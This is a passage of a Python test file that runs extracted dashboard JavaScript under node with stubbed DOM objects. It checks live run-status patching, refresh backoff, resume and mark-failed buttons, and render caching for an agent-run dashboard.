        start = _CORE_JS.index("function renderIfChanged(")
        fn = _CORE_JS[start : _CORE_JS.index("\n}\n", start) + 2]
        script = f"{fn}\nconst c = {{ innerHTML: '' }};\nlet hooks = 0;\n{body}"
        proc = subprocess.run(["node", "-e", script], capture_output=True, text=True, timeout=30, check=False)
        assert proc.returncode == 0, proc.stderr
        return json.loads(proc.stdout)

    def test_writes_only_when_the_key_changes_and_runs_the_hook_after_each_write(self) -> None:
        result = self._run(
            """
const r1 = renderIfChanged(c, '<a>', 'k1', () => { hooks++; });
c.innerHTML = '<typed>';
const r2 = renderIfChanged(c, '<a>', 'k1', () => { hooks++; });
const r3 = renderIfChanged(c, '<b>', 'k2', () => { hooks++; });
const r4 = renderIfChanged(c, '<c>', 'k3');
console.log(JSON.stringify([r1, r2, r3, r4, c.innerHTML, hooks]));
"""
        )
        assert result == [True, False, True, True, "<c>", 2], "an unchanged key leaves even a foreign edit in place"

    def test_the_key_is_stored_per_container(self) -> None:
        result = self._run(
            """
const other = { innerHTML: '' };
renderIfChanged(c, '<a>', 'k');
console.log(JSON.stringify([renderIfChanged(other, '<a>', 'k'), other.innerHTML]));
"""
        )
        assert result == [True, "<a>"]


class TestInitInteractivePipelineIsIdempotent:
    def test_rewiring_the_same_container_leaves_one_click_handler(self) -> None:
        require_node("node is required to run initInteractivePipeline")
        start = _CORE_JS.index("function initInteractivePipeline(")
        fn = _CORE_JS[start : _CORE_JS.index("\n}\n", start) + 2]
        script = f"""
const handlers = new Set();
const seg = {{ classList: {{ add() {{}}, remove() {{}} }}, getAttribute: () => 'develop' }};
const container = {{
  addEventListener: (t, h) => handlers.add(h),
  removeEventListener: (t, h) => handlers.delete(h),
  querySelectorAll: () => [seg],
}};
const scrolled = [];
const onStep = (s) => scrolled.push(s);
{fn}
initInteractivePipeline(container, onStep);
initInteractivePipeline(container, onStep);
initInteractivePipeline(container, onStep);
const click = {{ target: {{ closest: () => seg }} }};
handlers.forEach((h) => h(click));
console.log(JSON.stringify({{ handlers: handlers.size, scrolled }}));
"""
        proc = subprocess.run(["node", "-e", script], capture_output=True, text=True, timeout=30, check=False)
        assert proc.returncode == 0, proc.stderr
        assert json.loads(proc.stdout) == {"handlers": 1, "scrolled": ["develop"]}


class TestLiveRunDetailAndQueueRendering:
    """Source guards for the pages that patch in place instead of rebuilding on every update."""

    _RUN_DETAIL = page_source("run_detail")
    _QUEUE = page_source("queue")

    @staticmethod
    def _function(source: str, name: str) -> str:
        start = source.index(f"function {name}(")
        return source[start : source.index("\n}\n", start) + 2]

    def test_the_elapsed_ticker_lives_in_the_core_and_runs_once_at_one_second(self) -> None:
        assert "visibilityAwarePoll(tickElapsedTimers, 1000);" in _CORE_JS
        assert "tickElapsedTimers" not in _module_source("live-status").replace(
            "`tickElapsedTimers()` in core/status.js", ""
        )
        assert "setInterval(" not in self._RUN_DETAIL

    def test_patching_never_rebuilds_the_step_list_that_owns_the_output_stream(self) -> None:
        defined = set(re.findall(r"function (\w+)\(", self._RUN_DETAIL))
        reachable: set[str] = set()
        pending = ["patchRunHeader"]
        while pending:
            name = pending.pop()
            if name in reachable:
                continue
            reachable.add(name)
            # Comments and the inline onclick markup of a row name functions without calling them here.
            body = re.sub(r"//[^\n]*", "", self._function(self._RUN_DETAIL, name))
            pending.extend(n for n in defined if n != name and re.search(rf"(?<![\w'\"]){n}\(", body))
        patch_helpers = {"_syncStepRow", "_stepRowElement", "_insertStepRow", "_renderPipelineBar", "_renderRunInfo"}
        assert patch_helpers <= reachable
        # _refreshRun and _handleRunStatusMessage drive the patch path but reach renderRunDetail only for the one
        # terminal render, so they are checked for a direct call.
        for name in sorted(reachable | {"_refreshRun", "_handleRunStatusMessage", "_checkWaitingRun"}):
            body = self._function(self._RUN_DETAIL, name)
            assert "renderStepList(" not in body, name
            assert "_closeOutputStream(" not in body, name
        assert "renderStepList(steps, run)" in self._function(self._RUN_DETAIL, "renderRunDetail")

    def test_run_detail_rides_the_shared_status_channel_and_resyncs_on_open(self) -> None:
        start = self._function(self._RUN_DETAIL, "_startRunStatusChannel")
        assert "createSovaStatusChannel({" in start
        assert "onOpen: _refreshRun" in start
        assert "onFallbackPoll: _refreshRun" in start
        assert "new WebSocket" not in self._RUN_DETAIL

    def test_only_a_run_seen_in_a_push_can_be_declared_finished_by_its_absence(self) -> None:
        require_node("node is required to run the run detail push handler")
        handler = self._function(self._RUN_DETAIL, "_handleRunStatusMessage")
        script = f"""
let _RUN_ID = 7, _runSeenInPush = false, _pushedStatus = 'running', _pushedStep = 'develop', refreshes = 0;
let _runUnavailableStreak = 0, _runUnavailableToasted = false;
const _RUN_UNAVAILABLE_THRESHOLD = 3;
const showToast = () => {{}};
const els = {{ cost: {{ textContent: '' }}, duration: {{ innerHTML: 'x' }}, activity: {{ innerHTML: '' }} }};
globalThis.document = {{
  getElementById: () => els.cost,
  querySelector: (sel) => (sel.includes('activity') ? els.activity : els.duration),
}};
const liveElapsed = (s) => 'live:' + s;
const runActivityHtml = (run) => 'quiet:' + run.last_output_age_seconds;
const _refreshRun = () => {{ refreshes++; }};
const _runRefreshBackoff = () => false;
{handler}
const push = (runs) => _handleRunStatusMessage({{ type: 'status_update', runs }});
const mine = (extra) => Object.assign({{ run_id: 7, status: 'running', current_step: 'develop', cost_usd: '1.5',
  elapsed_seconds: 60 }}, extra);
push([]);
const absentFirst = refreshes;
push([mine()]);
const unchanged = refreshes;
const duration = els.duration.innerHTML;
const cost = els.cost.textContent;
const activity = els.activity.innerHTML;
push([mine({{ current_step: 'validate' }})]);
const stepMoved = refreshes;
push([mine({{ current_step: 'validate', elapsed_seconds: null }})]);
const nullElapsed = els.duration.innerHTML;
push([]);
const absentAfterSeen = refreshes;
push([]);
const absentAgain = refreshes;
_handleRunStatusMessage({{ type: 'agent_finished', run_id: 8, status: 'done' }});
const otherFinished = refreshes;
_handleRunStatusMessage({{ type: 'agent_finished', run_id: 7, status: 'done' }});
const mineFinished = refreshes;
_handleRunStatusMessage({{ type: 'agent_finished', run_id: '7', status: 'done' }});
const stringIdFinished = refreshes;
push([mine({{ run_id: '7', current_step: 'assess' }})]);
const stringIdPush = refreshes;
console.log(JSON.stringify({{ stringIdFinished, stringIdPush, absentFirst, unchanged, duration, cost, activity,
  stepMoved,
  nullElapsed, absentAfterSeen,
  absentAgain, otherFinished, mineFinished }}));
"""
        proc = subprocess.run(["node", "-e", script], capture_output=True, text=True, timeout=30, check=False)
        assert proc.returncode == 0, proc.stderr
        assert json.loads(proc.stdout) == {
            "absentFirst": 0,
            "unchanged": 0,
            "duration": "live:60",
            "cost": "$1.5000",
            "activity": "quiet:undefined",
            "stepMoved": 1,
            "nullElapsed": "",
            "absentAfterSeen": 2,
            "absentAgain": 2,
            "otherFinished": 2,
            "mineFinished": 3,
            "stringIdFinished": 4,
            "stringIdPush": 5,
        }

    def _run_node(self, script: str, *, module: bool = False) -> object:
        require_node("node is required to run the run detail helpers")
        argv = ["node", "--input-type=module", "-e", script] if module else ["node", "-e", script]
        proc = subprocess.run(argv, capture_output=True, text=True, timeout=30, check=False)
        assert proc.returncode == 0, proc.stderr
        return json.loads(proc.stdout)

    def test_mark_failed_is_offered_only_for_a_run_the_endpoint_can_still_fail(self) -> None:
        """mark_run_failed() refuses every terminal status, the restartable ones included."""
        apply = self._function(self._RUN_DETAIL, "_applyActionButtons")
        terminal = self._terminal_decl()
        is_live = self._function(self._RUN_DETAIL, "_isLive")
        script = f"""
const _RESTARTABLE = ['failed', 'interrupted', 'paused', 'stopped'];
let _restartableRun = null;
{terminal}
{is_live}
const btn = (id) => ({{ id, dataset: {{}}, hidden: true,
  classList: {{ toggle(cls, on) {{ btn.last[id] = on; }} }} }});
btn.last = {{}};
const buttons = {{ 'btn-resume': btn('btn-resume'), 'btn-mark-failed': btn('btn-mark-failed') }};
globalThis.document = {{ getElementById: (id) => buttons[id] }};
{apply}
const out = {{}};
for (const status of ['running', 'developing', 'pending', 'failed', 'interrupted', 'paused', 'stopped', 'done']) {{
  _applyActionButtons({{ status, issue_number: 1, role: 'developer', id: 2 }});
  out[status] = {{ markFailedHidden: btn.last['btn-mark-failed'], resumeHidden: btn.last['btn-resume'] }};
}}
console.log(JSON.stringify(out));
"""
        out = self._run_node(script)
        for status in ("running", "developing", "pending"):
            assert out[status] == {"markFailedHidden": False, "resumeHidden": True}, status
        for status in ("failed", "interrupted", "paused", "stopped"):
            assert out[status] == {"markFailedHidden": True, "resumeHidden": False}, status
        assert out["done"] == {"markFailedHidden": True, "resumeHidden": True}

    def test_resume_sends_real_values_for_a_run_with_no_issue_or_role(self) -> None:
        """A PR-only run has no issue number and may have no role: Resume must not send the text "null" for them,
        as a dataset string would."""
        apply = self._function(self._RUN_DETAIL, "_applyActionButtons")
        resume = "async " + self._function(self._RUN_DETAIL, "resumeRun")
        is_live = self._function(self._RUN_DETAIL, "_isLive")
        script = f"""
const _RESTARTABLE = ['failed', 'interrupted', 'paused', 'stopped'];
let _restartableRun = null;
const restartableRun = () => _restartableRun;
{self._terminal_decl()}
{is_live}
const el = () => ({{ dataset: {{}}, classList: {{ toggle() {{}} }} }});
const buttons = {{ 'btn-resume': el(), 'btn-mark-failed': el() }};
globalThis.document = {{ getElementById: (id) => buttons[id] }};
globalThis.window = {{ location: {{ href: '' }} }};
const sent = [];
globalThis.apiUrl = (p) => p;
globalThis.showToast = () => {{}};
globalThis.fetch = async (url, opts) => {{ sent.push(JSON.parse(opts.body)); return {{ ok: true }}; }};
{apply}
{resume}
_applyActionButtons({{ status: 'failed', issue_number: null, role: null, id: 9 }});
await resumeRun();
_applyActionButtons({{ status: 'stopped', issue_number: 12, role: 'command:review', id: 10 }});
await resumeRun();
_applyActionButtons({{ status: 'paused', issue_number: 13, role: 'developer', id: 11 }});
await resumeRun();
console.log(JSON.stringify(sent));
"""
        assert self._run_node(script, module=True) == [
            {"issue": "", "role": None, "force": True, "resume_run_id": 9},
            {"issue": "12", "role": None, "force": True, "resume_run_id": 10},
            {"issue": "13", "role": "developer", "force": True, "resume_run_id": 11},
        ]
        assert "dataset.issue" not in self._RUN_DETAIL

    def test_mark_failed_reports_the_error_body_of_a_run_that_already_finished(self) -> None:
        mark = "async " + self._function(self._RUN_DETAIL, "markFailed")
        script = f"""
const _RUN_ID = 7;
const toasts = [];
let reloads = 0;
const sovaConfirm = async () => true;
const apiUrl = (p) => p;
const showToast = (msg, kind) => toasts.push([msg, kind]);
const loadRunDetail = () => {{ reloads++; }};
let refreshes = 0;
const _refreshRun = () => {{ refreshes++; }};
let _runStatusChannel = null;
let body = {{ error: 'Run is already stopped' }};
globalThis.fetch = async () => ({{ ok: true, json: async () => body }});
{mark}
await markFailed();
body = {{ id: 7, status: 'failed' }};
await markFailed();
// A 204 or proxy-rewritten body is not JSON: the mark still went through, so the page still reloads.
globalThis.fetch = async () => ({{ ok: true, json: async () => {{ throw new SyntaxError('no body'); }} }});
await markFailed();
_runStatusChannel = {{}};
await markFailed();
console.log(JSON.stringify({{ toasts, reloads, refreshes }}));
"""
        assert self._run_node(script, module=True) == {
            "toasts": [["Error: Run is already stopped", "error"]],
            "reloads": 3,
            "refreshes": 1,
        }

    def test_live_patch_updates_the_run_info_only_when_the_branch_or_pr_changed(self) -> None:
        render = self._function(self._RUN_DETAIL, "_renderRunInfo")
        script = f"""
const _isLive = (s) => s === 'running';
const escapeHtml = (s) => String(s);
const prLink = (n) => '<a>#' + n + '</a>';
let _lastPushedRun = null, _lastPushedAt = 0;
const advanceRunStatus = (r) => r;
const runActivityHtml = (r) => (r ? 'act:' + r.last_output_age_seconds : '');
const info = {{
  innerHTML: '', hidden: false, classList: {{ remove() {{ info.hidden = false; }}, add() {{ info.hidden = true; }} }},
  querySelector() {{
    const m = this.innerHTML.match(/data-field="duration">([^<]*)</);
    return m ? {{ innerHTML: m[1] }} : null;
  }},
}};
globalThis.document = {{ getElementById: () => info }};
{render}
const _renderInfoEmpty = () => _renderRunInfo({{ status: 'interrupted', branch_name: null, pr_number: null,
  duration_formatted: '' }}, false);
const run = {{ status: 'running', branch_name: 'feat/x', pr_number: null, duration_formatted: '' }};
_renderRunInfo(run, false);
const initial = info.innerHTML;
_lastPushedRun = {{ last_output_age_seconds: 5 }};
_renderRunInfo(run, false);
const seeded = info.innerHTML;
_lastPushedRun = null;
_renderRunInfo(run, false);
info.innerHTML = info.innerHTML.replace('data-field="duration">', 'data-field="duration">3m');
const ticked = info.innerHTML;
_renderRunInfo(run, true);
const unchanged = info.innerHTML === ticked;
_renderRunInfo(Object.assign({{}}, run, {{ pr_number: 42 }}), true);
const withPr = info.innerHTML;
_renderRunInfo({{ status: 'done', branch_name: 'feat/x', pr_number: 42, duration_formatted: '9m' }}, false);
const final = info.innerHTML;
_renderInfoEmpty();
console.log(JSON.stringify({{ initial, seeded, unchanged, withPr, final,
  emptied: info.innerHTML, hidden: info.hidden }}));
"""
        out = self._run_node(script)
        assert "PR:" not in out["initial"]
        assert 'data-field="activity"></span>' in out["initial"]
        assert 'data-field="activity">act:5</span>' in out["seeded"], "a full render seeds the slot from the last push"
        assert out["unchanged"] is True
        assert "PR: <a>#42</a>" in out["withPr"]
        assert 'data-field="duration">3m<' in out["withPr"], "a live patch keeps the duration the push ticked in"
        assert 'data-field="duration">9m<' in out["final"], "the full render takes the run's own duration"
        assert out["emptied"] == "", "a terminal render with nothing to show drops the live duration slot"
        assert out["hidden"] is True

    def test_live_patch_adds_a_row_for_a_step_that_started_since_the_render(self) -> None:
        patch_fn = self._function(self._RUN_DETAIL, "patchRunHeader")
        insert = self._function(self._RUN_DETAIL, "_insertStepRow")
        sync = self._function(self._RUN_DETAIL, "_syncStepRow")
        element = self._function(self._RUN_DETAIL, "_stepRowElement")
        ensure = self._function(self._RUN_DETAIL, "ensureOutputStream")
        script = f"""
const order = [];
const rows = {{}};
const makeRow = (id) => {{
  const row = {{ id, querySelector: () => null,
    after(other) {{ order.splice(order.indexOf(id) + 1, 0, other.id); rows[other.id] = other; }} }};
  return row;
}};
const controls = {{ style: {{ display: 'none' }} }};
const list = {{
  innerHTML: '<p>No steps recorded</p>',
  querySelector: () => (order.length ? rows[order[0]] : null),
  insertBefore(row) {{ order.unshift(row.id); rows[row.id] = row; }},
}};
globalThis.document = {{
  getElementById: (id) => (id === 'step-list' ? list : id === 'step-list-controls' ? controls : rows[id] || null),
  createElement: () => {{
    const tpl = {{ content: {{}} }};
    Object.defineProperty(tpl, 'innerHTML', {{ set(html) {{ tpl.content.firstElementChild = makeRow(html); }} }});
    return tpl;
  }},
}};
const safeStepId = (n) => n;
const _stepRowHtml = (s, isTarget) => 'step-row-' + s.step_name + (isTarget ? ':target' : '');
const _stepStatusClasses = () => ({{ dot: '', text: '' }});
const formatDuration = () => '';
const _setRunStatusAndCost = () => {{}};
const _renderRunInfo = () => {{}};
const _applyActionButtons = () => {{}};
const _renderPipelineBar = () => {{}};
const ensured = [];
let _outputPane = null;
const _outputStream = {{ ensure: (id, status) => ensured.push([id, status]) }};
{element}
{insert}
{sync}
{ensure}
{patch_fn}
const run = {{ id: 7, status: 'running' }};
patchRunHeader(run, [{{ step_name: 'sync', status: 'running' }}]);
const first = {{ order: order.slice(), placeholder: list.innerHTML, controls: controls.style.display }};
patchRunHeader(run, [{{ step_name: 'sync', status: 'done' }}, {{ step_name: 'develop', status: 'running' }}]);
patchRunHeader(run, [{{ step_name: 'sync', status: 'done' }}, {{ step_name: 'assess', status: 'done' }},
  {{ step_name: 'develop', status: 'running' }}]);
const withoutPane = ensured.length;
_outputPane = {{}};
patchRunHeader({{ id: 7, status: 'paused' }}, [{{ step_name: 'sync', status: 'done' }}]);
patchRunHeader({{ id: 7, status: 'running' }}, [{{ step_name: 'sync', status: 'done' }}]);
console.log(JSON.stringify({{ first, order, withoutPane, ensured }}));
"""
        assert self._run_node(script) == {
            "first": {"order": ["step-row-sync"], "placeholder": "", "controls": ""},
            "order": ["step-row-sync", "step-row-assess", "step-row-develop"],
            "withoutPane": 0,
            "ensured": [[7, "paused"], [7, "running"]],
        }

    def test_a_rebuilt_step_list_gives_the_moved_pane_its_scroll_position_back(self) -> None:
        state_fn = self._function(self._RUN_DETAIL, "_outputScrollState")
        show = self._function(self._RUN_DETAIL, "_showOutput")
        script = f"""
const _OUTPUT_TAIL_SLACK = 80;
const makePane = (top, height) => ({{ id: 'inline-output-content', isConnected: true, scrollTop: top,
  scrollHeight: height, clientHeight: 100 }});
let _outputPane = null, _outputPaneRun = null;
let target = null;
const _outputRenderer = {{ setTarget: (el) => {{ target = el; }} }};
const _outputStream = {{ ensure() {{}} }};
let fresh = null;
globalThis.document = {{ getElementById: () => fresh }};
{state_fn}
{show}
const result = {{}};
// A reader scrolled up: the offset comes back. The element is detached by the rebuild, which reset its offset.
const run = {{ id: 7, status: 'running' }};
_outputPane = makePane(300, 1000); _outputPaneRun = 7;
const upState = _outputScrollState();
_outputPane.isConnected = false; _outputPane.scrollTop = 0;
fresh = {{ id: 'inline-output-content', replaceWith(el) {{ el.isConnected = true; }} }};
_showOutput(run, 'inline-output-content', upState);
result.up = [upState.tail, _outputPane.scrollTop];
// A reader following the tail lands at the bottom of the (possibly longer) content.
_outputPane = makePane(900, 1000); _outputPaneRun = 7;
const tailState = _outputScrollState();
_outputPane.isConnected = false; _outputPane.scrollTop = 0;
fresh = {{ id: 'inline-output-content', replaceWith(el) {{ el.isConnected = true; }} }};
_showOutput(run, 'inline-output-content', tailState);
result.tail = [tailState.tail, _outputPane.scrollTop];
// No pane attached: nothing to read.
_outputPane = null;
result.none = _outputScrollState();
console.log(JSON.stringify(result));
"""
        assert self._run_node(script) == {"up": [False, 300], "tail": [True, 1000], "none": None}

    def test_queue_label_dropdown_skips_unchanged_labels_and_reapplies_the_search(self) -> None:
        populate = self._function(self._QUEUE, "populateFilterDropdowns")
        assert "renderIfChanged(labelItemsContainer, labelHtml," in populate
        assert "activeFilters.labels" in populate[populate.index("renderIfChanged(") :]
        assert "function() { filterLabelDropdown(); }" in populate
        clear = self._function(self._QUEUE, "clearAllFilters")
        assert "labelSearch.value = ''" in clear
        assert "filterLabelDropdown();" in clear[clear.index("populateFilterDropdowns();") :]

    def test_a_refresh_asked_for_mid_fetch_runs_after_it_instead_of_being_dropped(self) -> None:
        require_node("node is required to run the run detail refresh")
        # _function() starts at "function", so the async keyword is restored for the awaits inside.
        refresh = "async " + self._function(self._RUN_DETAIL, "_refreshRun")
        script = f"""
const _RUN_ID = 7;
let _runRefreshing = false, _runRefreshQueued = false, _runSeenInPush = false, _pushedStatus = null;
let _pushedStep = null, _runStatusChannel = {{}};
const _isLive = (s) => s === 'running';
let _runQueuedFromAbsence = false, _runQueuedForce = false, _runRenderSeq = 0, _runRefreshFailures = 0;
let _runRefreshRetryAt = 0;
const _RUN_REFRESH_TOAST_AFTER = 3;
const _runRefreshBackoff = () => false;
const showToast = () => {{}};
const statuses = ['running', 'done'];
const rendered = [];
let fetches = 0;
const apiUrl = (p) => p;
const fetchAPI = async () => {{
  const status = statuses[fetches++];
  await null;
  return {{ run: {{ status }}, steps: [] }};
}};
const patchRunHeader = (run) => {{ rendered.push('patch:' + run.status); }};
const renderRunDetail = (run) => {{ rendered.push('full:' + run.status); _runStatusChannel = null; _runRenderSeq++; }};
{refresh}
const first = _refreshRun();
await _refreshRun();
await first;
await new Promise((r) => setTimeout(r, 0));
console.log(JSON.stringify({{ fetches, rendered }}));
"""
        proc = subprocess.run(
            ["node", "--input-type=module", "-e", script], capture_output=True, text=True, timeout=30, check=False
        )
        assert proc.returncode == 0, proc.stderr
        assert json.loads(proc.stdout) == {"fetches": 2, "rendered": ["patch:running", "full:done"]}

    def _terminal_decl(self) -> str:
        match = re.search(r"^var _STATUS_TERMINAL = .*;$", _CORE_JS, re.MULTILINE)
        assert match is not None
        return match.group(0)

    def _fn_src(self, source: str, name: str) -> str:
        body = self._function(source, name)
        return ("async " if f"async function {name}(" in source else "") + body

    def test_the_dashboard_terminal_table_matches_the_server_terminal_list(self) -> None:
        """One table decides liveness: a status the server pushes as live must not be terminal in core/status.js."""
        from sova.core.state import TASK_RUN_TERMINAL

        match = re.search(r"^var _STATUS_TERMINAL = \{(.*)\};$", _CORE_JS, re.MULTILINE)
        assert match is not None
        listed = {item.split(":")[0].strip() for item in match.group(1).split(",") if item.strip()}
        assert listed == set(TASK_RUN_TERMINAL)
        assert "_NON_TERMINAL" not in self._RUN_DETAIL

    def test_the_run_page_keeps_no_terminal_list_of_its_own(self) -> None:
        assert "var _TERMINAL" not in self._RUN_DETAIL
        assert "_OUTPUT_STREAM_DONE" not in self._RUN_DETAIL
        assert "_TERMINAL.indexOf" not in self._RUN_DETAIL
        assert "hasOwnProperty.call(_STATUS_TERMINAL, status)" in self._function(self._RUN_DETAIL, "_isLive")

    def test_the_run_detail_channel_leaves_the_socket_and_its_watchdog_to_the_shared_hub(self) -> None:
        start = self._function(self._RUN_DETAIL, "_startRunStatusChannel")
        assert "wsPath" not in start
        assert "staleAfterMs" not in start
        # The hub's watchdog is the one liveness check: 20s of silence, tested every 5s (20 to 25s), the same
        # bound the run page had with its own staleAfterMs.
        assert "var _SOCKET_WATCHDOG_MS = 20000;" in _CORE_JS
        assert "var _SOCKET_WATCHDOG_TICK_MS = 5000;" in _CORE_JS
        assert "}, _SOCKET_WATCHDOG_TICK_MS);" in _CORE_JS

    # A stub page for the run_detail script: every element is a permissive stub, so the real render, patch and
    # refresh functions run end to end and only the spies below record what they did.
    _RUN_PAGE = r"""
const makeEl = () => ({ innerHTML: '', textContent: '', className: '', dataset: {}, style: {}, _hidden: null,
  classList: { add() {}, remove() {}, toggle(cls, on) { this.owner._hidden = on; } },
  querySelector: () => null, querySelectorAll: () => [], after() {}, insertBefore() {}, firstChild: null });
const els = {};
const getEl = (id) => {
  if (id.startsWith('step-row-')) return null;
  if (!els[id]) {
    els[id] = makeEl();
    els[id].classList.owner = els[id];
  }
  return els[id];
};
getEl('step-list').querySelector = () => ({});
globalThis.document = { getElementById: getEl, querySelector: () => null,
  createElement: () => ({ content: { firstElementChild: makeEl() } }) };
console.error = (...a) => process.stderr.write(a.map((x) => (x && x.stack) || String(x)).join(' ') + '\n');
__TERMINAL__
const _RESTARTABLE = ['failed', 'interrupted', 'paused', 'stopped'];
let _restartableRun = null;
let _runStatusChannel = { stop() { stops++; } }, stops = 0;
let _runRefreshing = false, _runRefreshQueued = false, _runQueuedFromAbsence = false, _runSeenInPush = false;
let _runQueuedForce = false, _waitingChecking = false;
const _WAITING = ['paused', 'awaiting_approval'];
let _pushedStatus = null, _pushedStep = null, _runRenderSeq = 0, _runRefreshFailures = 0, _runRefreshRetryAt = 0;
let _RUN_ID = 7;
let _lastPushedRun = null, _lastPushedAt = 0;
const advanceRunStatus = (r) => r;
const runActivityHtml = () => '';
let _runUnavailableStreak = 0, _runUnavailableToasted = false;
const _RUN_UNAVAILABLE_THRESHOLD = 3;
const _RUN_REFRESH_TOAST_AFTER = 3;
const toasts = [];
const showToast = (m) => toasts.push(m);
const spies = { renderStepList: 0, closeStream: 0 };
const _outputPane = null; // a page with no pane attached has no stream to tell about a status patch
const renderStepList = () => { spies.renderStepList++; };
const _closeOutputStream = () => { spies.closeStream++; };
const _startRunStatusChannel = () => {};
const loadResources = () => {};
const loadRunChain = () => {};
const initInteractivePipeline = () => {};
const scrollToStep = () => {};
const issueOrPrLink = () => '';
const roleColor = () => ({ bg: '', text: '' });
const formatRole = (r) => r;
const escapeHtml = (s) => String(s);
const statusColor = () => '';
const setColorClasses = () => {};
const prLink = (n) => '#' + n;
const liveElapsed = (s) => 'live:' + s;
const formatDuration = () => '';
const safeStepId = (n) => n;
const _stepRowHtml = (s) => s.step_name;
const apiUrl = (p) => p;
const renderStepPipeline = (step) => 'bar:' + step;
const renderIfChanged = (c, html, key, after) => {
  if (c._renderKey === key) return false;
  c._renderKey = key;
  c.innerHTML = html;
  if (after) after(c);
  return true;
};
let nextPayload = null, gate = null, fetches = 0;
const fetchAPI = async () => {
  fetches++;
  const payload = nextPayload;
  if (gate) await gate;
  if (payload instanceof Error) throw payload;
  return payload;
};
const tick = () => new Promise((r) => setTimeout(r, 0));
const run = (status, step) => ({ id: 7, status, current_step: step, role: 'developer', total_cost_usd: '1',
  branch_name: 'feat/x', pr_number: null, duration_formatted: '' });
__FUNCTIONS__
"""

    def _run_page_script(self, body: str) -> str:
        names = (
            "_isLive _renderRunInfo _setRunStatusAndCost _renderPipelineBar _applyActionButtons _stepStatusClasses "
            "_stepRowElement _insertStepRow _syncStepRow patchRunHeader renderRunDetail _stopRunStatusChannel "
            "_runRefreshBackoff _refreshRun _checkWaitingRun "
            "_handleRunStatusMessage ensureOutputStream"
        ).split()
        funcs = "\n".join(self._fn_src(self._RUN_DETAIL, n) for n in names)
        page = self._RUN_PAGE.replace("__TERMINAL__", self._terminal_decl()).replace("__FUNCTIONS__", funcs)
        return page + body

    def test_a_live_refresh_never_closes_the_output_stream_and_only_the_terminal_one_renders_the_step_list(
        self,
    ) -> None:
        script = self._run_page_script(
            """
nextPayload = { run: run('running', 'develop'), steps: [{ step_name: 'develop', status: 'running' }] };
await _refreshRun();
nextPayload = { run: run('running', 'validate'), steps: [{ step_name: 'develop', status: 'done' },
  { step_name: 'validate', status: 'running' }] };
await _refreshRun();
const live = { ...spies, stops, channel: _runStatusChannel !== null, status: els['detail-status'].textContent };
nextPayload = { run: run('done', 'handoff'), steps: [{ step_name: 'develop', status: 'done' }] };
await _refreshRun();
console.log(JSON.stringify({ live, final: { ...spies, stops, channel: _runStatusChannel !== null } }));
"""
        )
        out = self._run_node(script, module=True)
        assert out["live"] == {"renderStepList": 0, "closeStream": 0, "stops": 0, "channel": True, "status": "running"}
        assert out["final"] == {"renderStepList": 1, "closeStream": 0, "stops": 1, "channel": False}

    def test_a_refresh_that_started_before_a_terminal_render_is_dropped(self) -> None:
        script = self._run_page_script(
            """
let release;
gate = new Promise((r) => { release = r; });
nextPayload = { run: run('running', 'develop'), steps: [] };
const stale = _refreshRun();
renderRunDetail(run('failed', 'develop'), []);
release();
await stale;
console.log(JSON.stringify({ status: els['detail-status'].textContent, markFailedHidden: els['btn-mark-failed']._hidden,
  resumeHidden: els['btn-resume']._hidden, bar: els['pipeline-bar'].innerHTML, channel: _runStatusChannel !== null }));
"""
        )
        out = self._run_node(script, module=True)
        assert out == {
            "status": "failed",
            "markFailedHidden": True,
            "resumeHidden": False,
            "bar": "bar:develop",
            "channel": False,
        }

    def test_refresh_failures_back_off_and_toast_once_and_keep_a_missed_absence_pending(self) -> None:
        script = self._run_page_script(
            """
nextPayload = new Error('500');
_runSeenInPush = true;
const push = (runs) => _handleRunStatusMessage({ type: 'status_update', runs });
push([]);
await tick();
const afterFirst = { fetches, seen: _runSeenInPush, failures: _runRefreshFailures };
push([]);
push([{ run_id: 7, status: 'running', current_step: 'validate', cost_usd: '1', elapsed_seconds: 5 }]);
await tick();
const inBackoff = { fetches, pushed: _pushedStatus };
await _refreshRun();
await _refreshRun(false, true);
const unforced = fetches;
const beforeToast = toasts.length;
for (let i = 0; i < 4; i++) await _refreshRun(false, true);
console.log(JSON.stringify({ afterFirst, inBackoff, unforced, beforeToast, toasts: toasts.length,
  delayMs: _runRefreshRetryAt - Date.now() > 50000 && _runRefreshRetryAt - Date.now() <= 60000 }));
"""
        )
        out = self._run_node(script, module=True)
        assert out["afterFirst"] == {"fetches": 1, "seen": True, "failures": 1}
        assert out["inBackoff"] == {"fetches": 1, "pushed": None}, "a push inside the backoff starts no fetch"
        assert out["unforced"] == 2, (
            "only a forced refresh fetches inside the backoff (the open, poll and tab return wait)"
        )
        assert out["beforeToast"] == 0, "two failures are not yet worth a toast"
        assert out["toasts"] == 1
        assert out["delayMs"] is True, "the wait is capped at 60s"

    def test_a_sustained_status_unavailable_run_refreshes_over_rest_and_toasts_once(self) -> None:
        script = self._run_page_script(
            """
nextPayload = { run: run('running', 'develop'), steps: [] };
const unavailable = () => _handleRunStatusMessage({ type: 'status_unavailable' });
unavailable();
unavailable();
await tick();
const belowThreshold = { fetches, toasts: toasts.length };
unavailable();
await tick();
unavailable();
await tick();
const sustained = { fetches, toasts: toasts.length, streak: _runUnavailableStreak };
_handleRunStatusMessage({ type: 'agent_finished', run_id: 99, status: 'done' });
const afterOtherFinished = _runUnavailableStreak;
_handleRunStatusMessage({ type: 'status_update', runs: [{ run_id: 7, status: 'running', current_step: 'develop',
  cost_usd: '1', elapsed_seconds: 5 }] });
const recovered = { streak: _runUnavailableStreak, toasted: _runUnavailableToasted };
nextPayload = new Error('500');
for (let i = 0; i < 3; i++) unavailable();
await tick();
const failing = fetches;
unavailable();
unavailable();
await tick();
console.log(JSON.stringify({ belowThreshold, sustained, afterOtherFinished, recovered, failing, inBackoff: fetches }));
"""
        )
        out = self._run_node(script, module=True)
        assert out["belowThreshold"] == {"fetches": 0, "toasts": 0}
        assert out["sustained"] == {"fetches": 2, "toasts": 1, "streak": 4}, "one toast, a refresh per further message"
        assert out["afterOtherFinished"] == 4, "an agent_finished mid-outage does not end it"
        assert out["recovered"] == {"streak": 0, "toasted": False}
        assert out["inBackoff"] == out["failing"], "a failing REST refresh backs off instead of retrying on each push"

    def test_a_queued_refresh_is_dropped_when_the_fetch_in_flight_failed(self) -> None:
        script = self._run_page_script(
            """
let release;
gate = new Promise((r) => { release = r; });
nextPayload = new Error('500');
const first = _refreshRun();
const queued = _refreshRun(true);
release();
await first;
await queued;
await tick();
console.log(JSON.stringify({ fetches, seen: _runSeenInPush, failures: _runRefreshFailures }));
"""
        )
        out = self._run_node(script, module=True)
        assert out == {"fetches": 1, "seen": True, "failures": 1}

